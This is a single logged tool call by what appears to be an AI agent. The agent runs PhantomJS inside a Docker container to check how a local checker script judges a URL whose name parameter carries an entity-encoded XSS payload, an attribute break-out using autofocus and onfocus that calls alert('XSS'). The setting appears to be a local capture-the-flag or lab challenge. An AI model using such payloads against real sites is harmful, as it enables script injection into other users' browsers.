# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"在容器内以 QT_QPA_PLATFORM=phantom 实测 check.js 对 autofocus/onfocus payload 的判定结果","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1,124","command":"docker exec c627181b3527 sh -c 'cd /python-docker \u0026\u0026 printf \"%s\\n\" \"http://localhost:5000/page?name=x%22%20autofocus%20onfocus=alert%26%2340%3B%26%2339%3BXSS%26%2339%3B%26%2341%3B\" | QT_QPA_PLATFORM=phantom timeout 25 phantomjs check.js 2\u003e\u00261 | head -20' 2\u003e\u00261 | head -40","timeout":40},"identifier":"verify_checkjs_payload"}
```

